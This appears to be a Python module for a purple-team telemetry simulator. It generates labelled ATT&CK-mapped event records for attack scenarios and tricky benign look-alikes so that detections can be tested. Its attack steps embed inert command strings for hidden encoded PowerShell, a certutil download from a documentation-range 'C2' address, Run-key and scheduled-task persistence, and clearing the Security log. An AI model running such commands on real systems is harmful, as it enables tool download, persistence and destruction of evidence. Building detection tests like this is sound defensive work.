"""Adversary telemetry simulator.

SAFETY: this module only *constructs data records*. It never executes commands, opens
sockets, touches the registry or writes the files it describes. "Outbound connections" are
metadata pointing at RFC 5737 documentation addresses (203.0.113.0/24, 198.51.100.0/24),
which are reserved and not routable. Command lines are inert strings. The one encoded
PowerShell argument decodes to a harmless ``Write-Output`` marker.

Runs are reproducible: all randomness derives from ``seed`` and timestamps from a fixed
``start_time``. Deterministic replay from fixture files is supported via :func:`load_fixture`.
"""
from __future__ import annotations

import base64
import json
import logging
import random
import uuid
from dataclasses import replace
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Callable, Iterable

from .models import ModelError, TelemetryEvent
from .scope_guard import ScopeGuard

logger = logging.getLogger(__name__)

DEFAULT_START = datetime(2026, 1, 15, 9, 0, 0, tzinfo=timezone.utc)
DEFAULT_SEED = 1337

EXTERNAL_C2_NET = "203.0.113"   # TEST-NET-3: simulated "external" adversary infrastructure
EXTERNAL_BENIGN_NET = "198.51.100"  # TEST-NET-2: simulated ordinary internet services

SYSTEM32 = "C:\\Windows\\System32"
PWSH_IMAGE = f"{SYSTEM32}\\WindowsPowerShell\\v1.0\\powershell.exe"


class ScenarioError(ValueError):
    """Unknown scenario name."""


class FixtureError(ValueError):
    """A fixture file is missing or malformed."""


# scenario name -> ordered step names (each maps to a ``_step_<name>`` method)
SCENARIOS: dict[str, tuple[str, ...]] = {
    "execution_encoded_powershell": ("encoded_powershell",),
    "exfil_nonstandard_port": ("exfil_nonstandard_port",),
    "persistence_run_key": ("run_key",),
    "persistence_scheduled_task": ("scheduled_task",),
    "defense_evasion_log_clear": ("log_clear",),
    "ingress_tool_transfer": ("tool_transfer",),
    "full_chain": (
        "encoded_powershell", "tool_transfer", "run_key", "scheduled_task", "exfil_nonstandard_port", "log_clear",
    ),
}


def _ts(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).isoformat(timespec="milliseconds").replace("+00:00", "Z")


def encoded_marker_payload(text: str = "Write-Output 'purple-pulse simulation marker'") -> str:
    """Base64(UTF-16LE) in the shape PowerShell's -EncodedCommand expects; decodes to harmless text."""
    return base64.b64encode(text.encode("utf-16-le")).decode("ascii")


class RedSimulator:
    """Generates labeled, ATT&CK-mapped telemetry for a target that passed the scope guard."""

    def __init__(self, guard: ScopeGuard, seed: int = DEFAULT_SEED, start_time: datetime | None = None) -> None:
        self._guard = guard
        self.seed = seed
        self.start_time = start_time or DEFAULT_START

    # ------------------------------------------------------------------ public
    @staticmethod
    def list_scenarios() -> list[str]:
        return sorted(SCENARIOS)

    def simulate(self, scenario: str, target: str) -> list[TelemetryEvent]:
        """Generate attack telemetry. The target is scope-checked *before* anything else."""
        host = self._guard.check(target)
        if scenario not in SCENARIOS:
            raise ScenarioError(f"unknown scenario {scenario!r}; choose from {self.list_scenarios()}")
        rng = random.Random(f"{self.seed}:{scenario}")
        clock = self.start_time
        events: list[TelemetryEvent] = []
        for step in SCENARIOS[scenario]:
            clock += timedelta(seconds=rng.randint(3, 45))
            events.extend(getattr(self, f"_step_{step}")(rng, host, clock, scenario))
        logger.info("simulated scenario", extra={"scenario": scenario, "events": len(events), "host": host})
        return events

    def benign_baseline(self, target: str, count: int = 40) -> list[TelemetryEvent]:
        """Generate ordinary administrative/user telemetry, including deliberately tricky look-alikes."""
        host = self._guard.check(target)
        if count < 1:
            raise ValueError("count must be >= 1")
        rng = random.Random(f"{self.seed}:benign")
        clock = self.start_time
        events: list[TelemetryEvent] = []
        for i in range(count):
            clock += timedelta(seconds=rng.randint(1, 30))
            template = _BENIGN_TEMPLATES[i % len(_BENIGN_TEMPLATES)]
            events.append(template(self, rng, host, clock))
        return events

    def replay(self, path: str | Path, target: str) -> list[TelemetryEvent]:
        """Deterministic replay of a fixture file for an in-scope target."""
        self._guard.check(target)
        return load_fixture(path)

    # ------------------------------------------------------------------ helpers
    @staticmethod
    def _event_id(rng: random.Random) -> str:
        return str(uuid.UUID(int=rng.getrandbits(128), version=4))

    def _make(self, rng: random.Random, host: str, when: datetime, event_type: str, **kw: object) -> TelemetryEvent:
        return TelemetryEvent(
            event_id=self._event_id(rng), timestamp=_ts(when), host=host, event_type=event_type, **kw  # type: ignore[arg-type]
        )

    def _attack(self, rng, host, when, event_type, scenario, technique, tactic, **kw) -> TelemetryEvent:
        return self._make(
            rng, host, when, event_type, label="attack", scenario=scenario, technique_id=technique, tactic=tactic, **kw
        )

    # ------------------------------------------------------------- attack steps
    def _step_encoded_powershell(self, rng, host, when, scenario) -> list[TelemetryEvent]:
        payload = encoded_marker_payload()
        return [self._attack(
            rng, host, when, "process_creation", scenario, "T1059.001", "execution",
            user=rng.choice(["labuser", "svc_sim"]),
            image=PWSH_IMAGE,
            command_line=f"powershell.exe -NoP -NonI -W Hidden -Enc {payload}",
            parent_image="C:\\Windows\\explorer.exe",
        )]

    def _step_tool_transfer(self, rng, host, when, scenario) -> list[TelemetryEvent]:
        n = rng.randint(10, 250)
        return [
            self._attack(
                rng, host, when, "process_creation", scenario, "T1105", "command-and-control",
                user="labuser", image=f"{SYSTEM32}\\certutil.exe",
                command_line=f"certutil.exe -urlcache -split -f http://{EXTERNAL_C2_NET}.{n}/sim_marker.txt C:\\Users\\Public\\sim_marker.txt",
                parent_image=f"{SYSTEM32}\\cmd.exe",
            ),
            self._attack(
                rng, host, when + timedelta(milliseconds=450), "file_event", scenario, "T1105", "command-and-control",
                user="labuser", image=f"{SYSTEM32}\\certutil.exe", file_path="C:\\Users\\Public\\sim_marker.txt",
            ),
        ]

    def _step_run_key(self, rng, host, when, scenario) -> list[TelemetryEvent]:
        return [self._attack(
            rng, host, when, "registry_event", scenario, "T1547.001", "persistence",
            user="labuser", image=PWSH_IMAGE,
            registry_key="HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            registry_value_name="PurplePulseSim",
            registry_value_data="C:\\Users\\Public\\sim_marker.exe",
        )]

    def _step_scheduled_task(self, rng, host, when, scenario) -> list[TelemetryEvent]:
        return [self._attack(
            rng, host, when, "process_creation", scenario, "T1053.005", "persistence",
            user="labuser", image=f"{SYSTEM32}\\schtasks.exe",
            command_line='schtasks.exe /create /sc minute /mo 5 /tn "PurplePulseSim" /tr "C:\\Users\\Public\\sim_marker.exe"',
            parent_image=f"{SYSTEM32}\\cmd.exe",
        )]

    def _step_exfil_nonstandard_port(self, rng, host, when, scenario) -> list[TelemetryEvent]:
        return [self._attack(
            rng, host, when, "network_connection", scenario, "T1041", "exfiltration",
            user="labuser", image=PWSH_IMAGE,
            dest_ip=f"{EXTERNAL_C2_NET}.{rng.randint(10, 250)}", dest_port=rng.choice([4444, 4443, 31337]),
            protocol="tcp", bytes_out=rng.randint(1_200_000, 9_000_000),
        )]

    def _step_log_clear(self, rng, host, when, scenario) -> list[TelemetryEvent]:
        return [self._attack(
            rng, host, when, "process_creation", scenario, "T1070.001", "defense-evasion",
            user="labuser", image=f"{SYSTEM32}\\wevtutil.exe",
            command_line="wevtutil.exe cl Security", parent_image=f"{SYSTEM32}\\cmd.exe",
        )]


# ---------------------------------------------------------------- benign templates
def _b(sim: RedSimulator, rng, host, when, event_type, **kw) -> TelemetryEvent:
    return sim._make(rng, host, when, event_type, label="benign", scenario="benign_baseline", **kw)


def _ben_chrome(sim, rng, host, when):
    exe = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"
    return _b(sim, rng, host, when, "process_creation", user="labuser", image=exe,
              command_line=f'"{exe}" --type=renderer --lang=en-US', parent_image=exe)


def _ben_ps_inventory(sim, rng, host, when):
    return _b(sim, rng, host, when, "process_creation", user="svc_ops", image=PWSH_IMAGE,
              command_line="powershell.exe -NoLogo -File C:\\Ops\\inventory.ps1", parent_image=f"{SYSTEM32}\\services.exe")


def _ben_ps_bypass_file(sim, rng, host, when):  # borderline: bypass flag alone must not alert
    return _b(sim, rng, host, when, "process_creation", user="svc_ops", image=PWSH_IMAGE,
              command_line="powershell.exe -ExecutionPolicy Bypass -File C:\\Ops\\patch_audit.ps1",
              parent_image=f"{SYSTEM32}\\services.exe")


def _ben_ps_encoding_param(sim, rng, host, when):  # look-alike: -Encoding is not -EncodedCommand
    return _b(sim, rng, host, when, "process_creation", user="labuser", image=PWSH_IMAGE,
              command_line='powershell.exe -Command "Get-Content C:\\logs\\app.log -Encoding UTF8 | Select-Object -Last 50"',
              parent_image=f"{SYSTEM32}\\cmd.exe")


def _ben_svchost(sim, rng, host, when):
    return _b(sim, rng, host, when, "process_creation", user="SYSTEM", image=f"{SYSTEM32}\\svchost.exe",
              command_line="svchost.exe -k netsvcs -p -s Schedule", parent_image=f"{SYSTEM32}\\services.exe")


def _ben_schtasks_query(sim, rng, host, when):
    return _b(sim, rng, host, when, "process_creation", user="svc_ops", image=f"{SYSTEM32}\\schtasks.exe",
              command_line="schtasks.exe /query /fo list", parent_image=f"{SYSTEM32}\\cmd.exe")


def _ben_schtasks_backup(sim, rng, host, when):  # legitimate scheduled task from Program Files
    return _b(sim, rng, host, when, "process_creation", user="svc_ops", image=f"{SYSTEM32}\\schtasks.exe",
              command_line='schtasks.exe /create /sc daily /tn NightlyBackup /tr "C:\\Program Files\\Backup\\backup.exe" /st 02:00',
              parent_image=f"{SYSTEM32}\\cmd.exe")


def _ben_certutil_hash(sim, rng, host, when):  # certutil used legitimately for hashing
    return _b(sim, rng, host, when, "process_creation", user="labuser", image=f"{SYSTEM32}\\certutil.exe",
              command_line="certutil.exe -hashfile C:\\Tools\\installer.msi SHA256", parent_image=f"{SYSTEM32}\\cmd.exe")


def _ben_wevtutil_query(sim, rng, host, when):
    return _b(sim, rng, host, when, "process_creation", user="svc_ops", image=f"{SYSTEM32}\\wevtutil.exe",
              command_line="wevtutil.exe qe System /c:5 /f:text", parent_image=f"{SYSTEM32}\\cmd.exe")


def _ben_https(sim, rng, host, when):
    return _b(sim, rng, host, when, "network_connection", user="labuser",
              image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
              dest_ip=f"{EXTERNAL_BENIGN_NET}.{rng.randint(2, 250)}", dest_port=443, protocol="tcp",
              bytes_out=rng.randint(500, 40_000))


def _ben_big_upload_https(sim, rng, host, when):  # large but over a standard port
    return _b(sim, rng, host, when, "network_connection", user="labuser",
              image="C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe",
              dest_ip=f"{EXTERNAL_BENIGN_NET}.{rng.randint(2, 250)}", dest_port=443, protocol="tcp",
              bytes_out=rng.randint(1_500_000, 6_000_000))


def _ben_ntp(sim, rng, host, when):
    return _b(sim, rng, host, when, "network_connection", user="SYSTEM", image=f"{SYSTEM32}\\svchost.exe",
              dest_ip=f"{EXTERNAL_BENIGN_NET}.7", dest_port=123, protocol="udp", bytes_out=76)


def _ben_dns(sim, rng, host, when):
    return _b(sim, rng, host, when, "network_connection", user="SYSTEM", image=f"{SYSTEM32}\\svchost.exe",
              dest_ip="10.10.0.2", dest_port=53, protocol="udp", bytes_out=rng.randint(40, 120))


def _ben_internal_app(sim, rng, host, when):  # unusual port but internal destination
    return _b(sim, rng, host, when, "network_connection", user="labuser", image="C:\\Apps\\inventory\\client.exe",
              dest_ip="10.10.0.20", dest_port=8080, protocol="tcp", bytes_out=rng.randint(200, 5_000))


def _ben_run_slack(sim, rng, host, when):
    return _b(sim, rng, host, when, "registry_event", user="labuser", image="C:\\Windows\\System32\\msiexec.exe",
              registry_key="HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", registry_value_name="Slack",
              registry_value_data="C:\\Program Files\\Slack\\slack.exe --startup")


def _ben_run_onedrive(sim, rng, host, when):  # AppData path, but known-good vendor location
    return _b(sim, rng, host, when, "registry_event", user="labuser",
              image="C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe",
              registry_key="HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", registry_value_name="OneDrive",
              registry_value_data="C:\\Users\\labuser\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe /background")


def _ben_office_file(sim, rng, host, when):
    return _b(sim, rng, host, when, "file_event", user="labuser",
              image="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
              file_path="C:\\Users\\labuser\\Documents\\report.docx")


_BENIGN_TEMPLATES: tuple[Callable[..., TelemetryEvent], ...] = (
    _ben_chrome, _ben_ps_inventory, _ben_https, _ben_ps_bypass_file, _ben_svchost, _ben_ntp,
    _ben_schtasks_query, _ben_internal_app, _ben_ps_encoding_param, _ben_run_slack, _ben_dns,
    _ben_schtasks_backup, _ben_certutil_hash, _ben_run_onedrive, _ben_wevtutil_query,
    _ben_big_upload_https, _ben_office_file,
)


# ----------------------------------------------------------------- fixture I/O
def load_fixture(path: str | Path) -> list[TelemetryEvent]:
    """Load a JSON Lines telemetry fixture, failing loudly on any malformed line."""
    p = Path(path)
    if not p.is_file():
        raise FixtureError(f"fixture not found: {p}")
    events: list[TelemetryEvent] = []
    with p.open("r", encoding="utf-8") as fh:
        for line_no, line in enumerate(fh, start=1):
            if not line.strip():
                continue
            try:
                events.append(TelemetryEvent.from_dict(json.loads(line)))
            except (json.JSONDecodeError, ModelError) as exc:
                raise FixtureError(f"{p}:{line_no}: {exc}") from exc
    if not events:
        raise FixtureError(f"fixture is empty: {p}")
    return events


def write_fixture(events: Iterable[TelemetryEvent], path: str | Path) -> int:
    """Write events as JSON Lines (stable key order) and return the number written."""
    p = Path(path)
    p.parent.mkdir(parents=True, exist_ok=True)
    n = 0
    with p.open("w", encoding="utf-8", newline="\n") as fh:
        for event in events:
            fh.write(json.dumps(event.to_dict(), sort_keys=True, ensure_ascii=True) + "\n")
            n += 1
    return n
